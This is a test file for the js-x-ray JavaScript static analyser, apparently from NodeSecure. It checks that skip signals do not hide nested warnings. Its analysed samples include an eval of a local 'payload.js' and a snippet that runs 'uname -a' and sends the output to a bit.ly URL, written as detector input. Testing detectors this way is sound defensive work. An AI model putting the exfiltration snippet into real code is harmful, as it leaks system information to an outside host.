// Import Node.js Dependencies
import assert from "node:assert";
import { describe, it } from "node:test";

// Import Third-party Dependencies
import type { ESTree } from "meriyah";

// Import Internal Dependencies
import {
  AstAnalyser,
  DefaultCollectableSet,
  type Dependency
} from "../../src/index.ts";
import type { Probe } from "../../src/ProbeRunner.ts";
import { extractDependencies, getWarningKind } from "../helpers.ts";

/**
 * @see https://github.com/NodeSecure/js-x-ray/issues/777
 */
describe("Signals.Skip must not hide unrelated detections in child nodes", () => {
  it("should report the dependency and sync I/O hidden in an eval argument", () => {
    const dependencySet = new DefaultCollectableSet<Dependency>("dependency");
    const { warnings } = new AstAnalyser({
      collectables: [dependencySet],
      optionalWarnings: ["synchronous-io"]
    }).analyse(`
      eval(require("fs").readFileSync(__dirname + "/payload.js", "utf8"));
    `);

    assert.deepEqual(getWarningKind(warnings), ["synchronous-io", "unsafe-stmt"]);
    assert.ok(extractDependencies(dependencySet).has("fs"));
  });

  it("should report the shady link hidden in an unsafe command callback", () => {
    const { warnings } = new AstAnalyser().analyse(`
      const { exec } = require("child_process");
      const https = require("https");

      exec("uname -a", (err, out) => https.get("https://bit.ly/x?d=" + out));
    `);

    assert.deepEqual(getWarningKind(warnings), ["shady-link", "unsafe-command"]);
    const shadyLink = warnings.find((warning) => warning.kind === "shady-link");
    assert.ok(shadyLink);
    assert.equal(shadyLink.value, "https://bit.ly/x?d=");
  });

  it("should walk the arguments of eval(...)(...) without reporting the callee twice", () => {
    const dependencySet = new DefaultCollectableSet<Dependency>("dependency");
    const { warnings } = new AstAnalyser({
      collectables: [dependencySet]
    }).analyse(`eval("x")(require("http"));`);

    assert.deepEqual(getWarningKind(warnings), ["unsafe-stmt"]);
    assert.ok(extractDependencies(dependencySet).has("http"));
  });

  it("should still ignore Function(\"return this\")() and new Function(\"return this\")()", () => {
    const { warnings } = new AstAnalyser().analyse(`
      Function("return this")();
      new Function("return this")();
    `);

    assert.strictEqual(warnings.length, 0);
  });

  it("should still prune the whole subtree when a custom probe returns Signals.Skip", () => {
    const skipVariableDeclaration: Probe = {
      name: "skipVariableDeclaration",
      validateNode(node: ESTree.Node): [boolean, any?] {
        return [node.type === "VariableDeclaration"];
      },
      main(_node, ctx) {
        return ctx.signals.Skip;
      }
    };

    const { warnings } = new AstAnalyser({
      customProbes: [skipVariableDeclaration]
    }).analyse(`const x = eval("y");`);

    assert.strictEqual(warnings.length, 0);
  });
});
